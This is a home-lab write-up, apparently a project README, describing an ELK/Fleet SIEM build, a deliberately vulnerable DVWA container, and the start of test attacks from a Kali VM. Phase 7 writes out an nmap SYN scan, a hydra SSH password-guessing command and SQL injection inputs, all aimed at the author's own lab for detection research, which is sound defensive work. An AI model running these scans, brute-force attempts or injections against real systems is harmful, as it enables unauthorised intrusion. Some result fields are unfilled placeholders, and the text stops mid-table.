<img src="docs/screenshots/12_kibana_home.png" alt="Kibana home page after login on elk-siem-node" width="700">

#### 9. First query in Dev Tools
In Kibana I opened Dev Tools (search for it in the top search field) and ran:

```
GET /
GET _cat/health?v
```

`GET /` returns the same JSON as the curl request, so Dev Tools sends the same API calls, just from a browser. `_cat/health` prints a short table. The result was:

```
epoch      timestamp cluster       status node.total node.data shards pri relo init unassign
1795913485 00:51:25  elasticsearch green  1          1         52     52   0    0    0

unassign.pri pending_tasks max_task_wait_time active_shards_percent
0            0             0                  100.0%
```

The status is `green`, and all 52 shards are active. I had expected `yellow` on a single node, because replica shards would have no second node to live on. My guess is that the system indices in this cluster have zero replicas, so nothing is waiting for a second node. I have not checked that yet, and I will look at it when I create the first data stream in Phase 4.

#### 10. Result and assessment
- **Result:** Elasticsearch runs on `elk-siem-node`, requires login, and listens on the lab-net address. Kibana is reachable from the Windows host on port 5601. Port 9200 is blocked from `target-node`. The cluster reports `green` with one node.
- **Assessment:** The stack works, with two parts I would not use in production. Kibana runs on plain HTTP, and the cluster has one node. I accepted both for the lab. The disk problem is solved, so there is room for the logs that Phase 4 and Phase 5 will bring in.
- **Problems I hit:**
  1. The Ubuntu installer had given the root volume only half of the 80 GB disk. I fixed it with `lvextend` before installing anything.
  2. Elasticsearch failed to start because the installer's `cluster.initial_master_nodes` line conflicted with `discovery.type: single-node`. I commented out the installer's line. The error was in `/var/log/elasticsearch/elasticsearch.log`, not in the `systemctl` output.
  3. The enrollment token wrote the NAT address to Kibana's configuration. I changed it to the lab address. I am not sure why it picked the NAT address.
  4. I restarted Kibana after changing its configuration. Starting it with `enable --now` alone was not enough.

Phase 4 installs Fleet Server and the Elastic Agent. That is where ports 8220 and 9200 get opened for `target-node`.



______________________________________



### Phase 4: Fleet Server and Elastic Agent

#### Background
With Elasticsearch and Kibana running, the next step is connecting the first monitored host. Elastic splits this into two parts. Fleet Server runs on the ELK node and hands out configuration. The Elastic Agent runs on each monitored host and sends data to Elasticsearch. I installed Fleet Server on `elk-siem-node` and the agent on `target-node`. Both used the Quick start path, which creates self-signed certificates. Most of the problems in this phase came from that.

#### 1. Checking the stack after the restart
```bash
sudo systemctl is-active elasticsearch kibana
```

`is-active` prints only the state of each service. It is quicker than `status` when I only want to confirm that everything came back up after a reboot.

Result: both services reported `active`.

#### 2. Setting the Fleet Server host
In Kibana I went to **Management > Fleet > Settings** and set the Fleet Server host to `https://192.168.100.10:8220`. Agents use this URL to reach Fleet, so it has to be the lab-net address. The NAT address is on another network, and `target-node` cannot reach it.

When I opened Fleet, it showed "Unable to initialize Fleet: Agent binary source needs encrypted saved object api key to be set".

<img src="docs/screenshots/13_fleet_init_error.png" alt="Fleet showing the encryption key error before the keys were added" width="600">


**Problem 1: Fleet needs encryption keys.** Fleet stores some saved objects encrypted in Elasticsearch, including the API key it uses to download agent binaries. Kibana needs an encryption key for that, and my configuration had none. I generated three random keys:

```bash
openssl rand -hex 32
```

`openssl rand` produces random bytes. `-hex 32` prints 32 bytes as 64 hexadecimal characters. Kibana requires at least 32 characters per key, so the length is fine. I ran the command three times and copied each result into the Kibana configuration file:

```bash
sudo nano /etc/kibana/kibana.yml
```

```yaml
xpack.encryptedSavedObjects.encryptionKey: "<key 1>"
xpack.security.encryptionKey: "<key 2>"
xpack.reporting.encryptionKey: "<key 3>"
```

`encryptedSavedObjects` is the one Fleet needs. `security` encrypts login sessions, and `reporting` encrypts generated reports. The Kibana documentation recommends setting all three together, so I did.

I kept the keys in a password manager, not in this README. Then I restarted Kibana, because it reads the file only at startup:

```bash
sudo systemctl restart kibana
sudo journalctl -u kibana -n 50 --no-pager
```

Result: after the restart, Fleet opened and showed the Agents, Agent policies and Settings tabs.

#### 3. The output pointed at the NAT address
In **Fleet > Settings > Outputs**, the default output was grey and locked, and it pointed to `https://192.168.95.156:9200`, the NAT address of `elk-siem-node`. Fleet shows outputs defined in the Kibana configuration file as locked, so the fix belongs in the file, not in the UI.

I found an `xpack.fleet.outputs` block in `/etc/kibana/kibana.yml` containing the NAT address. I do not know which step wrote it. The enrollment token from Phase 3 is one possibility, but I have not verified that.

This matters because `target-node` sends its data to this address. The NAT address is on another network, and the firewall rule only allows `192.168.100.20`. The agent would never have delivered any data.

```bash
sudo cp -p /etc/kibana/kibana.yml /etc/kibana/kibana.yml.bak
sudo sed -i 's/192\.168\.95\.156/192.168.100.10/g' /etc/kibana/kibana.yml
sudo grep -n "192.168" /etc/kibana/kibana.yml
```

`cp -p` copies the file and keeps its permissions and owner. The file belongs to root, so the backup has to keep that too. If something goes wrong, `sudo cp -p /etc/kibana/kibana.yml.bak /etc/kibana/kibana.yml` restores it.

`sed -i` edits the file in place. The pattern `s/old/new/g` replaces every occurrence of the old text with the new text on each line. I escaped the dots with backslashes, because an unescaped dot in a pattern matches any character. `grep -n` prints each matching line with its line number, so I could see that the address was replaced and nothing else was touched.

The same output block also contains a fingerprint of the Elasticsearch certificate authority. I changed only the address, not the authority, so the fingerprint still matches.

Then I restarted Kibana and checked the log.

```bash
sudo systemctl restart kibana
sudo journalctl -u kibana -n 30 --no-pager
```


#### 4. Opening the firewall for target-node
```bash
sudo ufw allow from 192.168.100.20 to any port 8220 proto tcp
sudo ufw allow from 192.168.100.20 to any port 9200 proto tcp
sudo ufw status numbered
```

Port 8220 is Fleet, and port 9200 is Elasticsearch. I limited both rules to the source address of `target-node`. The Phase 0 design says the monitored zone should reach these two ports on the SIEM and nothing else. The rules are narrow on purpose, because I will need to show that narrowing in the segmentation chapter.

From `target-node` I tested both ports:

```bash
curl -k -m 5 https://192.168.100.10:9200
curl -k -m 5 https://192.168.100.10:8220/api/status
```

`-k` skips certificate checks, because the certificate is not installed on `target-node` yet. `-m 5` gives up after five seconds. In Phase 3, port 9200 timed out from the same machine. After the rule was added, Elasticsearch answered with a `401` and a `security_exception`, which is the expected reply to a request without a login. Fleet answered with its status JSON.

Result:
- `https://192.168.100.10:9200`: `401` with `security_exception` ("missing authentication credentials for REST request [/]"). Elasticsearch is reachable, and it asks for a login.
- `https://192.168.100.10:8220/api/status`: `{"name":"fleet-server","status":"HEALTHY"}`. Fleet Server is reachable and healthy.

#### 5. Installing Fleet Server on elk-siem-node
In **Fleet > Agents > Add Fleet Server**, I chose **Quick start**. Kibana created a Fleet Server policy and a service token, and it gave me the install command. I ran the download and extraction steps from Kibana, then this:

```bash
cd elastic-agent-<VERSION>-linux-x86_64
sudo ./elastic-agent install \
  --fleet-server-es=https://192.168.100.10:9200 \
  --fleet-server-service-token=<SERVICE_TOKEN> \
  --fleet-server-policy=fleet-server-policy \
  --fleet-server-es-ca-trusted-fingerprint=<CA_FINGERPRINT> \
  --fleet-server-port=8220 \
  --install-servers
```

Each flag tells the installer something:

- `--fleet-server-es` is the Elasticsearch address that Fleet Server connects to.
- `--fleet-server-service-token` is the credential Fleet Server uses to write to Elasticsearch.
- `--fleet-server-policy` selects the policy Fleet Server gets its settings from.
- `--fleet-server-es-ca-trusted-fingerprint` tells Fleet Server which certificate authority to trust when it connects to Elasticsearch. The fingerprint is the authority's identity, not a password.
- `--fleet-server-port` is the port Fleet Server listens on for agents.
- `--install-servers` tells the installer to set up the Fleet Server component, not only the agent.

I had expected this install to need `--insecure`, because the Quick start certificate is self-signed. It did not. The fingerprint flag already lets Fleet Server verify Elasticsearch, so the connection is verified. That `--insecure` was a mistake in my earlier instructions.

Result: `sudo elastic-agent status` showed `fleet: HEALTHY, Connected` and `elastic-agent: HEALTHY, Running`.

#### 6. Installing the agent on target-node
Before installing, I made a policy for this host called `lab-target-linux`, so its configuration is separate from the Fleet Server policy. Then I used **Fleet > Agents > Add agent** with the Linux tar method, and I downloaded and extracted the agent as on the other host.

My first install command was the one Kibana showed, without `--insecure`:

```bash
sudo ./elastic-agent install --url=https://192.168.100.10:8220 --enrollment-token=<ENROLLMENT_TOKEN>
```

The install did not finish. It sat at "Waiting For Enroll..." and kept repeating the same warning, i canceled the process after 10 minutes. The terminal did not show the reason, so I read the enrollment log that the installer writes to `/tmp`:

```bash
grep -i -E "x509|certificate|unauthorized|token|timeout" /tmp/enroll.log
```

`grep -i` ignores capitalisation. `-E` lets me give several search words, separated by `|`, which means "any of these". Those words are the common ways enrollment fails, so the search shows the relevant lines and nothing else. The log said:

```
fail to execute request to fleet-server: x509: certificate signed by unknown authority, will retry in a moment
```

<img src="docs/screenshots/14_target_enroll_x509.png" alt="Enrollment log on target-node showing the x509 error" width="700">


That means the agent does not trust the certificate that Fleet Server presents. The Quick start certificate is self-signed, and `target-node` has no copy of it. The fingerprint flag from step 5 does not help here, because it is for Fleet Server talking to Elasticsearch. The agent talking to Fleet Server is a separate connection.

I removed and reran the install with `--insecure`, which tells the agent to skip that check:

```bash
sudo /usr/bin/elastic-agent uninstall
sudo ./elastic-agent install --url=https://192.168.100.10:8220 --enrollment-token=<ENROLLMENT_TOKEN> --insecure
```

Result: `Successfully enrolled the Elastic Agent` and `Elastic Agent has been successfully installed`. `sudo elastic-agent status` showed `fleet: HEALTHY, Connected` and `elastic-agent: HEALTHY, Running`.

<img src="docs/screenshots/15_target_node_agent_status.png" alt="elastic-agent status output on target-node" width="600">

#### 7. Verification
In **Fleet > Agents**, both agents showed as Healthy:

- `elk-siem-node`, policy `Fleet Server Policy`.
- `target-node`, policy `lab-target-linux`.

<img src="docs/screenshots/16_fleet_agents_healthy.png" alt="Fleet agents list in Kibana with both agents healthy" width="700">

Then I checked which addresses the services listen on:

```bash
sudo ss -tlnp | grep -E '8220|9200'
```

Fleet Server listens on `*:8220`, which means all addresses. That is the default for Fleet and it is protected by the firewall rule. Elasticsearch shows `*:9200`, which also means all addresses. `network.host` in `elasticsearch.yml` should have limited it to `192.168.100.10`, so this is an open item. The check is listed below.

Result: `LISTEN *:8220 (fleet-server)` and `LISTEN *:9200 (java)`. Both services listen on all network interfaces, not only on lab-net.


#### 8. Known weaknesses I accepted or still need to fix
- **`--insecure` on target-node.** The agent does not check the Fleet Server certificate, so another machine on lab-net could impersonate Fleet Server. In a lab where I control every host, this is a small risk, but it is real. The proper fix is a CA that issues a certificate with the IP address `192.168.100.10`, installed on `target-node`, and then removing the flag. I plan to do that after Phase 5, when there is data to check.
- **Elasticsearch listens on all addresses.** The output shows `*:9200`. This must be checked against `network.host` before Phase 5.
- **Kibana runs on plain HTTP.** This is carried over from Phase 3.

#### 9. Result and assessment
- **Result:** Fleet Server runs on `elk-siem-node`, and the agent on `target-node` is enrolled and Healthy. Both use the lab-net address for Fleet, and the firewall allows only `target-node` to reach ports 8220 and 9200.
- **Assessment:** The connection works, but it is not secure yet. The certificate problem is the first thing to fix, and the Elasticsearch listening address needs a check. No logs are collected yet, which is what Phase 5 is for.
- **Problems I hit:**
  1. Fleet refused to start until three encryption keys were set in `kibana.yml`.
  2. The default output pointed to the NAT address. I replaced it in the configuration file, after taking a backup.
  3. The agent on `target-node` could not enroll because it did not trust Fleet Server's self-signed certificate. I found the reason in `/tmp/enroll.log` and reran the install with `--insecure`.
  4. I first thought `--insecure` was needed for the Fleet Server install too. It was not, because the fingerprint flag already verifies Elasticsearch.

Phase 5 adds the System and Auditd Manager integrations on `target-node` and checks that logs reach Elasticsearch.



______________________________________

### Phase 5: Collecting baseline data

#### Background
Phase 4 connected `target-node` to Fleet, so the agent was running, but nothing was being collected yet. This phase turns on the data sources and checks that known actions reach Elasticsearch. I did not run any attacks. The goal is a baseline: a clear record of what the lab collects, so I can compare against it later.

This phase also reverses a decision from Phase 2. I had left auditd off `target-node`, because I thought `auth.log` would be enough. That was wrong for the techniques I plan to test. Creating a user, adding a cron job or editing a file under `/etc` leaves traces that do not show clearly in `auth.log`.

#### 0. Closing the open item from Phase 4
In Phase 4, Elasticsearch listened on all addresses for port 9200. The installer had written `http.host: 0.0.0.0` in the security autoconfiguration block at the top of `elasticsearch.yml`, and that setting overrides `network.host` for the HTTP port.

I first tried to fix it by adding a second `http.host` line under `network.host`. Elasticsearch did not start after that. The file had two settings with the same name, and I had not searched for the first one. I restored the file from a timestamped backup, then edited the existing line to `http.host: 192.168.100.10`.

I checked the result with three commands:

```bash
sudo grep -n "network.host" /etc/elasticsearch/elasticsearch.yml
sudo grep -n "http.host" /etc/elasticsearch/elasticsearch.yml
sudo ss -tlnp | grep 9200
```

`grep -n` prints the line number. `network.host` is active on line 120, and the copy on line 56 is commented out with `#`. `ss -tlnp` shows which address the port is bound to. Before the fix it showed `*:9200`, which means all addresses. After the fix it shows `[::ffff:192.168.100.10]:9200`. The `::ffff:` prefix is an IPv4 address written in IPv6 notation, which Linux uses when a program listens on IPv4 through an IPv6 socket.

Result: HTTP is bound to `192.168.100.10:9200`. Kibana and both agents stayed healthy, and `target-node` still gets the expected `401` from the API. I did not keep the log from the failed start, so I cannot say exactly which line stopped it. I only know that it was the duplicate setting.

Lesson: search for a setting with `grep` before adding it. Installers write configuration blocks, and a duplicate key is easy to miss.

#### 1. Installing auditd on target-node
```bash
sudo apt update && sudo apt install -y auditd audispd-plugins
sudo systemctl enable --now auditd
sudo auditctl -s
```

`auditd` is the kernel audit system. `audispd-plugins` lets other programs read its events. `enable --now` starts the service immediately and on every boot. `auditctl -s` prints the state of the audit system. I looked for `enabled 1` and `lost 0`. A non-zero `lost` would mean events were dropped, which would leave gaps in the data without any visible error.

Result:

```
enabled 1
failure 1
lost 0
backlog 0
```

No events were dropped, and the backlog was empty. `failure 1` means the kernel logs a warning if its buffer overflows, which is the default setting.

Later in this phase I stopped and disabled the standalone `auditd` service, so that only the Elastic Agent loads audit rules through the Auditd Manager integration. Two programs changing the same rules would make it unclear which configuration was active.

```bash
sudo systemctl stop auditd
sudo systemctl disable auditd
```

#### 2. System integration
In Kibana, under Integrations, I added **System** to the policy `lab-target-linux`. I kept three data streams on: auth logs (`/var/log/auth.log`), syslog (`/var/log/syslog`) and system metrics. Auth logs are the main source for the brute-force test in Phase 7. Metrics are not needed for detection, but they give the first dashboard something to show.

I added the integration to the existing policy on purpose. A new policy would not be attached to `target-node`, and the agent would collect nothing from it.

By mistake I added System twice, which created `system-2` and `system-3`. Section 7 describes how I found it and fixed it.

<img src="docs/screenshots/17_lab_target_linux_integrations.png" alt="lab-target-linux policy with Auditd Manager and one System integration" width="700">

#### 3. Auditd Manager integration
I added **Auditd Manager** to the same policy. The integration does not ship with a rule set. Its rules are entered in the **Audit rules** field of the integration, one rule per line, in the same format that `auditctl` uses. I entered four rules:

```
-w /etc/ -p wa -k etc_changes
-w /usr/bin/crontab -p x -k cron_exec
-w /etc/cron.d/ -p wa -k cron_changes
-a always,exit -F arch=b64 -S execve -F uid=0 -k root_exec
```

- `etc_changes` logs writes and attribute changes under `/etc`. Configuration changes are a common way to persist access or weaken a host.
- `cron_exec` logs when `crontab` runs.
- `cron_changes` logs changes to the system cron directory, where a scheduled job can be planted without going through `crontab`.
- `root_exec` logs every program started by root. It covers `sudo` commands, because `sudo` runs them as root.

After the policy was saved, I checked the rules on the host:

```bash
sudo auditctl -l
```

Result:

```
-a never,exit -S all -F pid=25209
-w /etc -p wa -k etc_changes
-w /usr/bin/crontab -p x -k cron_exec
-w /etc/cron.d -p wa -k cron_changes
-a always,exit -F arch=b64 -S execve -F uid=0 -F key=root_exec
```

All four rules I entered are loaded. The kernel shows the last one with an explicit `-F key=root_exec`, which is the same rule written in a longer form.

The first line is not one of mine. It excludes one process, PID 25209, from auditing. I checked what that process is:

```bash
ps -p 25209 -o pid,comm,args
```

Result: PID 25209 is `elastic-otel-co`, the OpenTelemetry collector that the Elastic Agent runs internally to ship its data. The rule appears to keep the agent from logging its own activity, which would otherwise feed back into the data it collects. I did not write that rule, so I will watch whether it hides anything I need.

Session View is not enabled. The integration documents an optional session-data setting that adds broad `execve` rules for process trees. I left it off for now. The four rules above cover the actions the Phase 7 and 8 tests will use, and the broad rules would add a lot of noise. It can be turned on later.

#### 4. UFW log through Custom Logs
In Phase 2 I turned on firewall logging on both hosts, but I had not sent the log to Elastic. I first checked that the file existed:

```bash
sudo ls -l /var/log/ufw.log
sudo tail -n 3 /var/log/ufw.log
```

The file only appears after ufw blocks something. I added **Custom Logs** in Kibana, pointed at `/var/log/ufw.log`, in the policy `lab-target-linux`. Then I made a blocked connection from the Windows host to the NAT address of `target-node`:

```powershell
Test-NetConnection -ComputerName 192.168.95.155 -Port 22
```

The firewall allows SSH only from lab-net, so the attempt was blocked and logged. In Discover, with `host.name : "target-node" and message : "UFW BLOCK"`, three lines appeared at 02:17. Each one shows `SRC=192.168.95.1`, which is the Windows host's address on the NAT network, and `DST=192.168.95.155 DPT=22`. The `IN=ens33` field is the NAT interface. The three packet IDs are consecutive, which most likely means three SYN retransmissions from one connection attempt.

My first search covered 02:00 to 02:15, before I ran the test, so it returned only the SSH login. That is why I did not see the block until I widened the time range.

Custom Logs stores each line as text in the `message` field. It does not split out `source.ip` or `destination.port`. Parsing those fields is a separate task, and I will do it in Phase 8, when the detection rules need them.

<img src="docs/screenshots/18_discover_ufw_block.png" alt="Discover showing UFW BLOCK lines from the Windows host to target-node port 22, and the SSH login" width="800">

#### 5. Known activity on target-node
I noted the time before creating any activity:

```bash
date -u
```

Then I connected from PowerShell and ran three commands on `target-node`:

```powershell
ssh ubuntu@192.168.100.20
```

```bash
sudo id
sudo ls /root
exit
```

`sudo id` runs a command as root and prints the user information, which produces a `sudo` line in `auth.log` and an audit event under `root_exec`. `sudo ls /root` does the same with another command. `exit` closes the SSH session and produces a logout event. The actions have known content and known times, so I can check the data against them.

I also ran some `grep` commands on `auth.log` while checking things. Those were logged too, because I ran them with `sudo`. That is a useful reminder that my own checks show up in the logs.

#### 6. Checking the data in Elasticsearch
In Dev Tools I ran:

```
GET logs-*/_count
GET _data_stream?filter_path=data_streams.name
```

The count was 87666 documents across 9 shards, with no failed shards. That count was taken before I fixed the duplicate System integration, so it includes duplicate documents that are still in the index. The data streams include `logs-auditd_manager.auditd-default`, `logs-system.auth-default`, and several `logs-elastic_agent.*` streams for the agent's own health data. The UFW data is in `[data stream name, check the list]`.

The auditd data: `[count from GET logs-auditd_manager.auditd-*/_count, and whether the root_exec events from the sudo commands are visible]`.

In Discover I searched for the known events:

```
host.name : "target-node" and (message : "TTY" or event.action : "ssh_login")
```

The parentheses matter. KQL gives `or` lower precedence than `and`, so without them the query would match any `ssh_login` event on any host. I search on `message` for sudo, because the `event.action` field is empty on those lines. Only the SSH login has `ssh_login` in `event.action`.

After the fix, each event appears once. The results show the SSH login at 02:11:20 (`Accepted publickey for ubuntu from 192.168.100.1`), `sudo id` at 02:11:52 and `sudo ls /root` at 02:11:55, all with the host name `target-node`.

<img src="docs/screenshots/19_discover_auth_events.png" alt="Discover showing one row per event from target-node: SSH login, sudo id and sudo ls /root" width="800">

#### 7. Problem: duplicate System integration
The policy listed `system-2` and `system-3`, both System integrations. Both read `/var/log/auth.log` and `/var/log/syslog`, so every event was stored twice. I noticed it when the Discover timeline showed each sudo line and the SSH login two times with the same timestamp.

I fixed it in Fleet. Under **Agent policies > lab-target-linux** I opened `system-3`, chose **Actions > Delete integration**, and kept `system-2`. I then ran `sudo id` once on `target-node`. In Discover the new event appears as one row.

I did not delete the old duplicate documents. They are still in the index, which is why the count in section 6 includes them. The events from after the fix are clean.

#### 8. Result and assessment
- **Result:** `target-node` sends auth logs, syslog, system metrics, auditd events and UFW lines to Elasticsearch. The known SSH and sudo activity appears once per event, with the right host name and timestamps. A blocked connection from the NAT network shows up as a `UFW BLOCK` line. The four audit rules I entered are loaded on the host.
- **Assessment:** The baseline works. The audit rules are narrow on purpose. They watch `/etc`, `crontab`, the system cron directory, and commands run by root. They do not record commands by ordinary users, so a change made by a non-root account outside those paths will not show up. The `-a never` rule for the agent's own collector is expected. Session View is off. The UFW data is unparsed text until Phase 8. The duplicate System integration was my mistake. I found it by comparing the policy list with the Discover timeline, not from the agent's status, and it inflated the counts until I fixed it.
- **Problems I hit:**
  1. The `http.host` change in Phase 4 needed a second look, which is described in section 0.
  2. I added System twice. It is fixed in section 7.
  3. My first UFW search used a time range that ended before the test, so the block looked missing. Widening the range showed it.
  4. The standalone auditd service and the agent could both manage audit rules. I stopped and disabled the standalone service, so the agent is the only one loading rules.

Phase 6 installs DVWA on `target-node`, which gives the attacks in Phase 7 something to hit.



______________________________________




### Phase 6: DVWA target

#### Background

Phase 5 gave me a baseline of what `target-node` sends to Elastic. Phase 7 needs a web target that Kali can attack. I chose DVWA (Damn Vulnerable Web Application) because its pages are weak on purpose and its security level can be changed. I have used DVWA before on other machines, but in this phase I set it up from scratch, so the steps are documented here. I run it in a Docker container. This keeps DVWA's files, processes and database out of the rest of target-node, which makes it easier to remove or reset. It does not make the target isolated from the host, because the container shares the host kernel, and I found in section 5 that published ports bypass the firewall.

I have kept the steps in the order I did them. Section 5 is where my plan turned out to be wrong.

#### 1. Installing Docker
```bash
sudo apt update
sudo apt install -y docker.io
sudo systemctl enable --now docker
sudo docker run --rm hello-world
```

I used the `docker.io` package from Ubuntu's own repository. It is simpler to keep updated in a lab than adding Docker's repository. `enable --now` starts the Docker service now and on every boot. `docker run --rm hello-world` downloads a small test image and runs it, and `--rm` removes the container when it exits. The "Hello from Docker!" message shows that the runtime works and that the NAT adapter can reach the image registry.

Result: "Hello from Docker!" was printed.

#### 2. Log folder on the host
```bash
sudo mkdir -p /var/log/dvwa
```

Apache inside the container writes its access log to `/var/log/apache2`, inside the container. I mount a host folder over that path, so the same log is also a file on `target-node`. The Elastic agent reads files on the host and not inside containers. This is how the web traffic reaches Elastic, without a Docker-specific integration.

#### 3. Starting DVWA
```bash
sudo docker run -d --name dvwa --restart unless-stopped \
  -p 192.168.100.20:80:80 \
  -v /var/log/dvwa:/var/log/apache2 \
  vulnerables/web-dvwa
```

- `-d` runs the container in the background.
- `--name dvwa` gives the container a name I can use in later commands.
- `--restart unless-stopped` starts it after a reboot, unless I have stopped it myself. That matches the shutdown and startup order I use for the lab.
- `-p 192.168.100.20:80:80` publishes container port 80 on host port 80. The address before the first colon limits the listener to the lab-net address.
- `-v` shares the log folder between the host and the container.
- `vulnerables/web-dvwa` is the image. The first run downloads several layers.

Result: the image downloaded and the container started. `docker ps` shows it as `Up`.

#### 4. Checking the container and the bind address
```bash
sudo docker ps
sudo ss -tlnp | grep ':80 '
```

`docker ps` shows the container as `Up` with the port `192.168.100.20:80->80/tcp`. `ss` shows the listener on `192.168.100.20:80`. The process that owns it is `docker-proxy`, not Apache. Docker starts that process to handle published ports.

<img src="docs/screenshots/20_docker_ps_and_bind.png" alt="docker ps and ss output showing DVWA bound to the lab-net address on target-node" width="700">

#### 5. Reachability: what I expected and what I found
My plan relied on the bind address for access control. I did not add a `ufw` rule for port 80. I expected that to be enough, and in addition, Phase 2 set this host to deny incoming traffic by default, with only SSH allowed from lab-net. So I expected port 80 to be blocked by the firewall too. The tests showed otherwise.

| Client | Address tested | Result |
|---|---|---|
| `target-node` (local) | `192.168.100.20:80` | `HTTP/1.1 302 Found`, `Location: login.php` |
| Windows host | `192.168.100.20:80` | `HTTP/1.1 302 Found` |
| Windows host | `192.168.95.155:80` (NAT) | `Connection timed out after 5015 ms` |
| `kali` | `192.168.100.20:80` | `HTTP/1.1 302 Found`, and the DVWA login page loads in the browser |
| `kali` | `192.168.100.10:9200` | `Connection timed out after 5002 ms` |

What this means:

- Kali reached port 80 even though the firewall denies inbound traffic by default and has no rule for port 80. Docker writes its own forwarding rules for published ports, and in this setup those rules were not stopped by `ufw`. I have not yet traced the exact rule path with `iptables`. That is the first thing I will check in chapter 11, where I want to control published ports with the `DOCKER-USER` chain.
- The NAT address timed out. The bind address is what keeps the container off that network, and this is the access limit I can rely on right now. A timeout and not a refusal means that nothing answers on that address at all.
- Kali did not reach Elasticsearch on port 9200. The rule from Phase 4 allows 9200 only from `192.168.100.20`. My planning assumed that a flat lab network would let Kali reach it. That was wrong. The network is flat for routing, but `ufw` still restricts each port on each host.

<img src="docs/screenshots/21_dvwa_login_from_kali.png" alt="DVWA login page reached from the Kali attacker VM over lab-net" width="400">

#### 6. DVWA setup
I opened `http://192.168.100.20/setup.php` in the browser on the Windows host and pressed **Create / Reset Database**. The setup page reported:

- PHP 7.0.30 on Apache 2.4.25 (Debian). This is an old PHP release on purpose. DVWA needs it to show its vulnerabilities.
- The web server name `192.168.100.20`, and a MySQL host of `127.0.0.1` inside the container, with a dedicated database user. I do not copy the database credentials here.
- `allow_url_include` shown as Disabled in red. That only matters for the file inclusion labs, which I am not using, so I left it unchanged.

I logged in as `admin` with DVWA's default password. The account exists only in this lab. The first response from the server already sets the cookie `security=low`, before any login. So the security level is Low from the first request. I will confirm this again at the start of Phase 7.

#### 7. Web access log in Elastic
```bash
sudo ls -l /var/log/dvwa/
sudo tail -n 3 /var/log/dvwa/access.log
```

The access log is written to `/var/log/dvwa/access.log` on the host. I added **Custom Logs** to `lab-target-linux` with that path and the dataset name `dvwa`.

In Discover, `host.name : "target-node" and message : "GET"` shows the requests with their source addresses. The result includes requests from `192.168.100.1` (the Windows host) and from `192.168.100.30` (Kali). The Kali requests are the kind of traffic the Phase 7 attacks will produce. The source address is part of the message text, not a separate field, until Phase 8.

The `sudo docker run` command I used also appears in the sudo events from Phase 5, so the container setup itself is recorded.

<img src="docs/screenshots/22_discover_dvwa_access.png" alt="Discover showing DVWA access log entries from the Windows host and from the Kali attacker VM" width="800">

#### 8. Known weaknesses
- **Published port 80 is reachable from lab-net despite the firewall default.** This is the main finding of the phase. The fix belongs in chapter 11. I will verify the rule path with `iptables` first.
- **The DVWA image is a training image.** I did not build or review it. It is reachable only from lab-net.
- **Old software by design.** PHP 7.0 and Apache 2.4.25 are deliberately outdated, so the target stays vulnerable.
- **Web log is unparsed.** Source address, path and status code sit in the message text until Phase 8.
- **Only port 80 and port 9200 were tested from Kali.** The flat network means Kali can reach any port that each host's firewall allows. I have not tested the others in this phase.

#### 9. Result and assessment
- **Result:** DVWA runs in a container on `target-node` and answers on `192.168.100.20:80`. It is reachable from the Windows host and from Kali, and it is not reachable from the NAT address. Web requests reach Elastic with their source addresses in the message text. Elasticsearch on port 9200 is not reachable from Kali.
- **Assessment:** The target works, and Phase 7 has a realistic path from Kali. The bind address keeps the container off the NAT network. The firewall did not limit port 80 on lab-net as I had assumed, and that is the most useful thing I learned here.
- **Problems I hit:**
  1. My plan assumed `ufw` would restrict port 80. The Kali test showed that it did not. I have documented the result above and will verify the mechanism in chapter 11.
  2. My expectation that Kali could reach Elasticsearch on the flat network was wrong. The Phase 4 rule was working, and the test confirmed it.

Phase 7 runs the attacks from Kali against this target, one at a time. Before each attack I will write down what I expect to see in Discover.




_______________________________________________



### Phase 7: Attacks from the attacker VM

#### Background
In Phase 6 I gave Kali a web target that answers on lab-net. This phase runs a small set of known techniques from Kali against `target-node`, one at a time, and records what the lab collects. The goal is not to break anything. It is to see what each technique leaves in the logs, so the detection rules in Phase 8 are based on evidence.

I wrote down what I expected before each run. Some expectations were wrong, and I describe those where they happened.

#### Rules I followed
- Only `target-node` (`192.168.100.20`) was a target. Nothing else on the lab network was touched.
- One technique at a time. I ran `date -R` before and after each run. It prints the time with a numeric offset, which made it easy to find the matching events in Elastic.
- The target logs are in UTC, while Discover shows my browser time (UTC+1 here). All times below are Discover times unless I say otherwise.
- I removed every test artifact after its test and checked that none was left.

For the SSH test I used a short list of common passwords. I do not list them here.

#### 0. Preparation
On `target-node`, before the first attack:

```bash
sudo elastic-agent status
sudo auditctl -l
sudo docker ps
```

Result: the agent reported `HEALTHY` for both the Fleet connection and the running agent. The audit rules from Phase 5 were loaded, including the exclusion rule for the agent's own collector. The DVWA container had been up for about 40 minutes.

On Kali, I checked the tools and made a working folder:

```bash
which nmap hydra curl
mkdir -p phase7 && cd phase7
```

Result: all three tools were installed in `/usr/bin`.

#### 1. Port scan (T1046)
```bash
date -R
sudo nmap -sS -p 1-1000 192.168.100.20
date -R
```

I used a SYN scan of ports 1 to 1000. nmap found ports 22 and 80 open and reported 998 ports as filtered (no response).

Expected: many `UFW BLOCK` lines from `192.168.100.30`, and no blocks for the open ports.

Observed: the blocks arrived on lab-net (`IN=ens37`), as expected, and ports 22 and 80 were not blocked. One of the lines looked like this:

```
[UFW BLOCK] IN=ens37 ... SRC=192.168.100.30 DST=192.168.100.20 ... PROTO=TCP SPT=56064 DPT=143 ... SYN
```

The search `host.name : "target-node" and message : "UFW BLOCK" and message : "SRC=192.168.100.30"` returned `[total count from Discover]` entries for the 21:42 run. The first ten lines I looked at covered ports 110, 23, 587, 135, 143, 993, 25, 53 and 443.

Note: the NAT test in Phase 4 went through `ens33`, and this scan came in on `ens37`. The two tests reached the host through different adapters.

<img src="docs/screenshots/23_discover_ufw_scan.png" alt="Discover showing UFW BLOCK lines from Kali during the nmap SYN scan" width="900">

#### 2. SSH password guessing (T1110)
```bash
date -R
hydra -l ubuntu -P ./passwords.txt -t 4 ssh://192.168.100.20
date -R
```

Expected: many failed-login lines for `ubuntu` from `192.168.100.30`.

Observed: hydra stopped at the start:

```
[ERROR] target ssh://192.168.100.20:22/ does not support password authentication (method reply 4).
```

The target refused the password method before any password was tried. This is the Phase 2 hardening working. It also means this test did not produce the failed-login pattern I wanted to detect. The only related event in the logs was one line:

```
Disconnected from authenticating user ubuntu 192.168.100.30 port 57642 [preauth]
```

I have not tested repeated password failures in this phase. To get that data I would have to enable password login on purpose, which weakens the setup, so I have not done it.

#### 3. SQL injection (T1190)
On the SQL Injection page at Security Level Low, I submitted five values, one at a time:

```
date -R
# five requests in the browser
date -R
```

| # | Input | Time (Discover) | HTTP status | Response size | Observation |
|---|---|---|---|---|---|
| 1 | `1` | 22:13:59 | 200 | 1793 | Normal result, the reference |
| 2 | `1'` | 22:14:04 | 200 | 505 | Database error page, still status 200 |
